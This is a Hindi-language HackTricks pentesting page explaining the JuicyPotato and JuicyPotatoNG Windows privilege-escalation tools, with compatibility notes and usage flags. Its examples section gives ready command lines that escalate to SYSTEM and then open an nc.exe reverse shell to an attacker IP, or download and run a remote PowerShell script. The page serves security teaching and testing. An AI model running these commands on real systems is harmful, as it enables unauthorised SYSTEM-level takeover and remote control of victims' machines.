# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato पुराना हो चुका है। यह आम तौर पर Windows 10 1803 / Windows Server 2016 तक के संस्करणों पर काम करता है। Windows 10 1809 / Server 2019 से शुरू किए गए Microsoft के बदलावों ने मूल तकनीक को निष्क्रिय कर दिया। उन बिल्ड और नए संस्करणों के लिए PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato और अन्य जैसे आधुनिक विकल्पों पर विचार करें। नए विकल्पों और उनके उपयोग के लिए नीचे दिया गया पृष्ठ देखें।

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (गोल्डन विशेषाधिकारों का दुरुपयोग) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_का मीठा रूप_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, थोड़ा रस मिलाकर; यानी **Windows Service Accounts से NT तक का एक और लोकल प्रिविलेज एस्केलेशन टूल AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>आप juicypotato यहाँ से डाउनलोड कर सकते हैं: [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>अनुकूलता के त्वरित नोट

- जब मौजूदा संदर्भ में SeImpersonatePrivilege या SeAssignPrimaryTokenPrivilege हो, तो यह Windows 10 1803 और Windows Server 2016 तक विश्वसनीय रूप से काम करता है।
- Windows 10 1809 / Windows Server 2019 और बाद के संस्करणों में Microsoft की सुरक्षा-सख्ती के कारण यह काम नहीं करता। उन बिल्ड के लिए ऊपर दिए गए विकल्पों को प्राथमिकता दें।

### सारांश <a href="#summary" id="summary"></a>

[**juicy-potato Readme से**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) और इसके [वेरिएंट](https://github.com/decoder-it/lonelypotato) विशेषाधिकार वृद्धि की उस शृंखला का उपयोग करते हैं जो [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [सेवा](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) `127.0.0.1:6666` पर MiTM लिसनर चलाती है, और जब आपके पास `SeImpersonate` या `SeAssignPrimaryToken` विशेषाधिकार होते हैं। Windows बिल्ड की समीक्षा के दौरान हमें एक ऐसा सेटअप मिला जिसमें `BITS` को जानबूझकर अक्षम किया गया था और पोर्ट `6666` पहले से इस्तेमाल में था।

हमने [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) को हथियारबंद करने का फ़ैसला किया: **Juicy Potato का स्वागत करें**।

> सिद्धांत के लिए [Rotten Potato - Service Accounts से SYSTEM तक विशेषाधिकार वृद्धि](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) देखें और लिंक व संदर्भों की शृंखला का अनुसरण करें।<sup>[[4]](#references)</sup>

`BITS` के अलावा, कई COM सर्वरों का दुरुपयोग किया जा सकता है। उन्हें बस यह करना होगा:

1. मौजूदा उपयोगकर्ता द्वारा इंस्टैंशिएट किए जा सकना; आम तौर पर यह एक “सर्विस उपयोगकर्ता” होता है जिसके पास प्रतिरूपण विशेषाधिकार होते हैं
2. `IMarshal` इंटरफ़ेस लागू करना
3. उन्नत उपयोगकर्ता (SYSTEM, Administrator, …) के रूप में चलना

कुछ परीक्षणों के बाद हमने Windows के कई संस्करणों पर [दिलचस्प CLSID](http://ohpe.it/juicy-potato/CLSID/) की एक विस्तृत सूची प्राप्त की और उसका परीक्षण किया।

### रसीले विवरण <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato आपको ये करने देता है:<sup>[[1]](#references)</sup>

- **लक्ष्य CLSID** _अपनी पसंद का कोई भी CLSID चुनें।_ [_यहाँ_](http://ohpe.it/juicy-potato/CLSID/) _आप OS के अनुसार व्यवस्थित सूची पा सकते हैं।_
- **COM लिसनिंग पोर्ट** _अपनी पसंद का COM लिसनिंग पोर्ट तय करें (मार्शल किए गए हार्डकोडेड 6666 के बजाय)_
- **COM लिसनिंग IP पता** _सर्वर को किसी भी IP पर बाइंड करें_
- **प्रोसेस निर्माण मोड** _प्रतिरूपित उपयोगकर्ता के विशेषाधिकारों के आधार पर, आप इनमें से चुन सकते हैं:_
  - `CreateProcessWithToken` (`SeImpersonate` आवश्यक है)
  - `CreateProcessAsUser` (`SeAssignPrimaryToken` आवश्यक है)
  - `both`
- **लॉन्च करने के लिए प्रोसेस** _यदि एक्सप्लॉइट सफल होता है, तो एक एक्ज़ीक्यूटेबल या स्क्रिप्ट लॉन्च करें_
- **प्रोसेस आर्ग्युमेंट** _लॉन्च किए गए प्रोसेस के आर्ग्युमेंट को अपनी ज़रूरत के अनुसार बदलें_
- **RPC सर्वर पता** _गुप्त तरीके से काम करने के लिए, आप किसी बाहरी RPC सर्वर से प्रमाणित हो सकते हैं_
- **RPC सर्वर पोर्ट** _यह तब उपयोगी है जब आप किसी बाहरी सर्वर से प्रमाणित होना चाहते हैं और फ़ायरवॉल पोर्ट `135` को ब्लॉक कर रहा हो…_
- **परीक्षण मोड** _मुख्यतः परीक्षण के लिए, जैसे CLSID का परीक्षण करना। यह DCOM बनाता है और टोकन के उपयोगकर्ता का नाम प्रिंट करता है। परीक्षण के लिए देखें_ [_यहाँ_](http://ohpe.it/juicy-potato/Test/)

### उपयोग <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### अंतिम विचार <a href="#final-thoughts" id="final-thoughts"></a>

[**juicy-potato की Readme से**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

यदि उपयोगकर्ता के पास `SeImpersonate` या `SeAssignPrimaryToken` विशेषाधिकार हैं, तो आप **SYSTEM** हैं।

इन सभी COM सर्वरों के दुरुपयोग को रोकना लगभग असंभव है। आप `DCOMCNFG` के ज़रिए इन ऑब्जेक्ट्स की अनुमतियाँ बदलने के बारे में सोच सकते हैं, लेकिन शुभकामनाएँ—यह चुनौतीपूर्ण होगा।

वास्तविक समाधान उन संवेदनशील खातों और एप्लिकेशनों को सुरक्षित रखना है जो `* SERVICE` खातों के तहत चलते हैं। `DCOM` को रोकने से यह एक्सप्लॉइट निश्चित रूप से बाधित होगा, लेकिन अंतर्निहित OS पर इसका गंभीर प्रभाव पड़ सकता है।

स्रोत: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 और उसके बाद)

JuicyPotatoNG इन चीज़ों को मिलाकर आधुनिक Windows पर JuicyPotato-शैली के लोकल विशेषाधिकार-वृद्धि हमले को फिर से संभव बनाता है:<sup>[[2]](#references)</sup>
- चुने हुए पोर्ट पर स्थानीय RPC सर्वर के लिए DCOM OXID रिज़ॉल्यूशन, जिससे पुराना हार्डकोडेड 127.0.0.1:6666 लिसनर इस्तेमाल नहीं करना पड़ता।
- इनबाउंड SYSTEM प्रमाणीकरण को कैप्चर और प्रतिरूपित करने के लिए SSPI हुक, जिसके लिए RpcImpersonateClient की आवश्यकता नहीं होती। इससे CreateProcessAsUser भी सक्षम होता है, जब केवल SeAssignPrimaryTokenPrivilege मौजूद हो।
- DCOM सक्रियण संबंधी बाधाओं को पूरा करने की तरकीबें (जैसे, PrintNotify / ActiveX Installer Service क्लास को लक्ष्य बनाते समय पहले की INTERACTIVE-समूह आवश्यकता)।

महत्वपूर्ण नोट (बिल्ड के अनुसार व्यवहार में बदलाव):<sup>[[2]](#references)</sup>
- सितंबर 2022: शुरुआती तकनीक समर्थित Windows 10/11 और Server लक्ष्यों पर “INTERACTIVE trick” का उपयोग करके काम करती थी।
- लेखकों का जनवरी 2023 का अपडेट: Microsoft ने बाद में INTERACTIVE trick को ब्लॉक कर दिया। लेखकों की पोस्ट के अनुसार, एक अलग CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) एक्सप्लॉइटेशन को फिर से संभव बनाता है, लेकिन केवल Windows 11 / Server 2022 पर।

बुनियादी उपयोग (और फ़्लैग के लिए help देखें):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

यदि आप Windows 10 1809 / Server 2019 को लक्ष्य बना रहे हैं, जहाँ क्लासिक JuicyPotato पर पैच लगाया जा चुका है, तो ऊपर लिंक किए गए विकल्पों (RoguePotato, PrintSpoofer, EfsPotato/GodPotato आदि) को प्राथमिकता दें। बिल्ड और सेवा की स्थिति के आधार पर NG कुछ परिस्थितियों में उपयोगी हो सकता है।

## <span class="translation-source-anchor" id="examples"></span>उदाहरण

नोट: आज़माने के लिए CLSID की सूची के लिए [यह पृष्ठ](https://ohpe.it/juicy-potato/CLSID/) देखें।

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>nc.exe रिवर्स शेल प्राप्त करें

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Powershell रिवर्स शेल

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>नया CMD लॉन्च करें (यदि आपके पास RDP एक्सेस है)

![Powershell रिवर्स शेल - नया CMD लॉन्च करें (यदि आपके पास RDP एक्सेस है): नया CMD लॉन्च करें (यदि आपके पास RDP एक्सेस है)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>CLSID संबंधी समस्याएँ

अक्सर, JuicyPotato का डिफ़ॉल्ट CLSID **काम नहीं करता** और एक्सप्लॉइट विफल हो जाता है। आमतौर पर, **काम करने वाला CLSID** खोजने के लिए कई बार प्रयास करने पड़ते हैं। किसी खास ऑपरेटिंग सिस्टम के लिए आज़माने योग्य CLSID की सूची पाने के लिए, यह पृष्ठ देखें:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**CLSID जाँचें**

सबसे पहले, आपको juicypotato.exe के अलावा कुछ अन्य executable फ़ाइलों की आवश्यकता होगी।

[Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) डाउनलोड करें और उसे अपने PS सत्र में लोड करें, फिर [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1) डाउनलोड करके चलाएँ। यह स्क्रिप्ट जाँच के लिए संभावित CLSID की एक सूची बनाएगी।

इसके बाद [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)डाउनलोड करें (CLSID सूची और juicypotato executable के पथ बदलें) और उसे चलाएँ। यह हर CLSID को आज़माना शुरू करेगा, और **जब पोर्ट नंबर बदल जाएगा, तो इसका मतलब होगा कि CLSID काम कर गया**।

काम करने वाले CLSID को **पैरामीटर -c का उपयोग करके** **जाँचें**

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Juicy Potato रीडमी (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [JuicyPotato को दूसरा मौका देना: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato प्रोजेक्ट पृष्ठ (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - सेवा खातों से SYSTEM तक विशेषाधिकार वृद्धि](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
